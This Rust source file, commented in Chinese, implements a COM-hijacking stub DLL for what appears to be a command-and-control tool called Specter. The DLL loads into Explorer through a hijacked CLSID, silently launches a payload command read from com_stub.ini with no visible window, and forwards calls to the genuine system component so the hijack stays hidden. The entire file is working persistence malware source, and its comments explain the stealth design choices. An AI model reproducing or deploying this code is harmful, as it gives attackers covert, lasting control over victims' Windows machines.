//! COM 劫持用的极薄 in-proc 服务器（DLL）。
//!
//! 为什么需要它：COM 劫持的 `InprocServer32` 只能指向 DLL，而本项目的载荷是 exe，
//! 不能直接当 DLL 用。这个 DLL 不含任何 C2 业务，只做两件事：
//!   1. 被 Explorer 加载时，读同目录 `com_stub.ini` 的第一条命令行，把真正的载荷拉起来；
//!   2. 把 `DllGetClassObject` 转发给系统原本注册的实现（HKLM 下的同名 CLSID），
//!      让被劫持的组件功能不退化。
//!
//! 为什么不在 `DllMain` 里启动进程：`DllMain` 执行时加载器锁还没释放，在里面
//! `CreateProcess` 可能死锁（新进程要加载 DLL，而它会等同一把锁）。
//! 所以真正的动作放在 `DllGetClassObject` —— 那是 Explorer 正常调用 COM 的时刻。
//!
//! 为什么只启动一次：Explorer 可能对同一个 CLSID 反复调用；用 `Once` 保证一个
//! 宿主进程里只拉一次载荷，避免同一台机器上出现多条重复会话。

// 这个 crate 只在 Windows 上有意义；其它目标编出空 CDylib 即可，方便 workspace 统一 check。
#![cfg(windows)]
// Win32 FFI 全部是 unsafe；集中在文件头放开，每个调用点仍写 SAFETY 注释。
#![allow(unsafe_code)]

use std::ffi::c_void;
use std::path::PathBuf;
use std::sync::Once;
use std::sync::atomic::{AtomicPtr, Ordering};

use windows_sys::Win32::Foundation::{CloseHandle, ERROR_SUCCESS};
use windows_sys::Win32::System::LibraryLoader::{GetModuleFileNameW, GetProcAddress, LoadLibraryW};
use windows_sys::Win32::System::Registry::{HKEY_LOCAL_MACHINE, RRF_RT_REG_SZ, RegGetValueW};
use windows_sys::Win32::System::Threading::{
    CREATE_NO_WINDOW, CreateProcessW, PROCESS_INFORMATION, STARTUPINFOW,
};
use windows_sys::core::GUID;

/// 与被劫持的 CLSID 保持一致（Specter 侧见 `dispatch/persist.rs` 的 `COM_HIJACK_CLSID`）。
/// 转发时必须用同一个 GUID 去 HKLM 找系统原本的实现。
const HIJACKED_CLSID: &str = "{42aedc87-2188-41fd-b9a3-0c966feabec1}";

/// COM 约定：类工厂拿不到时返回这个 HRESULT，调用方会当成「组件不可用」处理。
/// 值来自 winerror.h 的 `CLASS_E_CLASSNOTAVAILABLE`（0x80040111）。
const CLASS_E_CLASSNOTAVAILABLE: i32 = 0x8004_0111u32 as i32;

/// COM 约定：DLL 里没有常驻对象时 `DllCanUnloadNow` 返回 S_FALSE（=1），表示可以卸载。
const S_FALSE: i32 = 1;

/// `DllMain` 的 `fdwReason`：进程附着。只有这一步需要记录模块句柄。
const DLL_PROCESS_ATTACH: u32 = 1;

/// 配置文件固定放在 DLL 同目录，Specter 安装 COM 劫持时写它。
const INI_FILE_NAME: &str = "com_stub.ini";

/// 记录本 DLL 的模块句柄：`GetModuleFileNameW(本句柄)` 才能拿到 DLL 自己的路径。
/// 不能用 `std::env::current_exe()` —— 那拿到的是宿主进程（explorer.exe）。
static MODULE_HANDLE: AtomicPtr<c_void> = AtomicPtr::new(std::ptr::null_mut());

/// 保证一个宿主进程只拉起一次载荷。
static SPAWN_ONCE: Once = Once::new();

#[unsafe(no_mangle)]
pub extern "system" fn DllMain(module: *mut c_void, reason: u32, _reserved: *mut c_void) -> i32 {
    if reason == DLL_PROCESS_ATTACH {
        MODULE_HANDLE.store(module, Ordering::SeqCst);
    }
    // 返回 TRUE 表示加载成功；这里不做任何耗时或有副作用的操作。
    1
}

#[unsafe(no_mangle)]
pub extern "system" fn DllCanUnloadNow() -> i32 {
    S_FALSE
}

/// COM 加载 in-proc 服务器时第一个调用的导出。
///
/// `rclsid` / `riid` / `ppv` 是 COM 的标准三件套，原样转发给系统实现，
/// 因此被劫持的组件（如任务栏跳转列表）仍然能正常工作。
#[unsafe(no_mangle)]
pub extern "system" fn DllGetClassObject(
    rclsid: *const GUID,
    riid: *const GUID,
    ppv: *mut *mut c_void,
) -> i32 {
    SPAWN_ONCE.call_once(spawn_payload_once);
    forward_to_system(rclsid, riid, ppv)
}

/// 读 `com_stub.ini` 并拉起载荷；任何一步失败都静默返回，不影响 COM 转发。
fn spawn_payload_once() {
    let Some(ini) = ini_path() else { return };
    let Ok(text) = std::fs::read_to_string(&ini) else { return };
    let Some(command_line) = first_command_line(&text) else { return };
    spawn_detached(&command_line);
}

/// 取第一条有效命令行：跳过空行和 `#` / `;` 开头的注释，方便操作员在 ini 里写说明。
fn first_command_line(text: &str) -> Option<String> {
    text.lines()
        .map(str::trim)
        .find(|line| !line.is_empty() && !line.starts_with('#') && !line.starts_with(';'))
        .map(str::to_owned)
}

/// 定位 `com_stub.ini`：与本 DLL 同目录。
fn ini_path() -> Option<PathBuf> {
    let module = MODULE_HANDLE.load(Ordering::SeqCst);
    if module.is_null() {
        return None;
    }
    // 32768 是 Windows 路径上限（扩展路径 MAX_PATH 的 32 倍余量），一次取够避免循环。
    let mut buf = vec![0u16; 32_768];
    // SAFETY: module 是本模块句柄（DllMain 记录）；buf 可写且长度随指针一起传入。
    let len = unsafe { GetModuleFileNameW(module, buf.as_mut_ptr(), buf.len() as u32) };
    if len == 0 || len as usize >= buf.len() {
        return None;
    }
    let dll_path = PathBuf::from(String::from_utf16_lossy(&buf[..len as usize]));
    dll_path.parent().map(|dir| dir.join(INI_FILE_NAME))
}

/// 用 `CreateProcessW` 拉起命令行。整条命令行交给系统解析，因此 ini 里可以带参数。
fn spawn_detached(command_line: &str) {
    let mut cmd: Vec<u16> = command_line.encode_utf16().chain(std::iter::once(0)).collect();
    // SAFETY: STARTUPINFOW 全是 POD，零值即「使用默认值」，只需正确填写 cb。
    let mut startup: STARTUPINFOW = unsafe { std::mem::zeroed() };
    startup.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
    // SAFETY: PROCESS_INFORMATION 同样是 POD，零值是 CreateProcessW 接受的初始值。
    let mut process: PROCESS_INFORMATION = unsafe { std::mem::zeroed() };

    // SAFETY: cmd 是以 NUL 结尾的可变 UTF-16 缓冲（CreateProcessW 可能就地改写它）；
    // 其余指针为空表示继承当前环境与工作目录；CREATE_NO_WINDOW 避免闪控制台窗口。
    let ok = unsafe {
        CreateProcessW(
            std::ptr::null(),
            cmd.as_mut_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            0,
            CREATE_NO_WINDOW,
            std::ptr::null_mut(),
            std::ptr::null(),
            &startup,
            &mut process,
        )
    };
    if ok != 0 {
        // SAFETY: 两个句柄都是上一步成功创建、且我们不再使用的有效句柄。
        unsafe {
            CloseHandle(process.hThread);
            CloseHandle(process.hProcess);
        }
    }
}

/// 转发给 HKLM 里注册的系统实现；读不到或加载失败就按「组件不可用」返回。
fn forward_to_system(rclsid: *const GUID, riid: *const GUID, ppv: *mut *mut c_void) -> i32 {
    let Some(real_dll) = real_inproc_server() else {
        return CLASS_E_CLASSNOTAVAILABLE;
    };
    // 防御性检查：如果 HKLM 也被指到我们的 stub（不该发生），直接放弃，避免递归加载自己。
    if real_dll.to_ascii_lowercase().contains("com_stub") {
        return CLASS_E_CLASSNOTAVAILABLE;
    }

    let wide: Vec<u16> = real_dll.encode_utf16().chain(std::iter::once(0)).collect();
    // SAFETY: wide 是以 NUL 结尾的 UTF-16 字符串。
    let module = unsafe { LoadLibraryW(wide.as_ptr()) };
    if module.is_null() {
        return CLASS_E_CLASSNOTAVAILABLE;
    }

    // SAFETY: 导出名是编译期固定的 NUL 结尾 ASCII 字面量。
    let Some(proc) = (unsafe { GetProcAddress(module, c"DllGetClassObject".as_ptr().cast()) })
    else {
        return CLASS_E_CLASSNOTAVAILABLE;
    };
    // SAFETY: COM 规范固定了 DllGetClassObject 的签名；proc 来自真实 DLL 的导出表。
    let get_class_object: extern "system" fn(*const GUID, *const GUID, *mut *mut c_void) -> i32 =
        unsafe { std::mem::transmute(proc) };
    get_class_object(rclsid, riid, ppv)
}

/// 读 `HKLM\SOFTWARE\Classes\CLSID\{被劫持的 CLSID}\InprocServer32` 的默认值。
fn real_inproc_server() -> Option<String> {
    let subkey = format!("SOFTWARE\\Classes\\CLSID\\{HIJACKED_CLSID}\\InprocServer32");
    let subkey_w: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();

    // 第一次调用只为拿长度：pvData 传空，系统把所需字节数写回 size。
    let mut size_bytes: u32 = 0;
    // SAFETY: subkey_w 是 NUL 结尾；pdwtype / pvdata 允许为空；pcbdata 指向有效 u32。
    let status = unsafe {
        RegGetValueW(
            HKEY_LOCAL_MACHINE,
            subkey_w.as_ptr(),
            std::ptr::null(),
            RRF_RT_REG_SZ,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            &mut size_bytes,
        )
    };
    if status != ERROR_SUCCESS || size_bytes == 0 {
        return None;
    }

    // 长度是字节数，UTF-16 每字符 2 字节；多留一个字符给结尾的 NUL。
    let mut buf = vec![0u16; size_bytes as usize / 2 + 1];
    let mut buf_bytes = (buf.len() * 2) as u32;
    // SAFETY: buf 可写且容量由 buf_bytes 准确描述；其余参数同上一次调用。
    let status = unsafe {
        RegGetValueW(
            HKEY_LOCAL_MACHINE,
            subkey_w.as_ptr(),
            std::ptr::null(),
            RRF_RT_REG_SZ,
            std::ptr::null_mut(),
            buf.as_mut_ptr().cast(),
            &mut buf_bytes,
        )
    };
    if status != ERROR_SUCCESS {
        return None;
    }

    let len = buf.iter().position(|&c| c == 0).unwrap_or(buf.len());
    let path = String::from_utf16_lossy(&buf[..len]);
    if path.is_empty() { None } else { Some(path) }
}
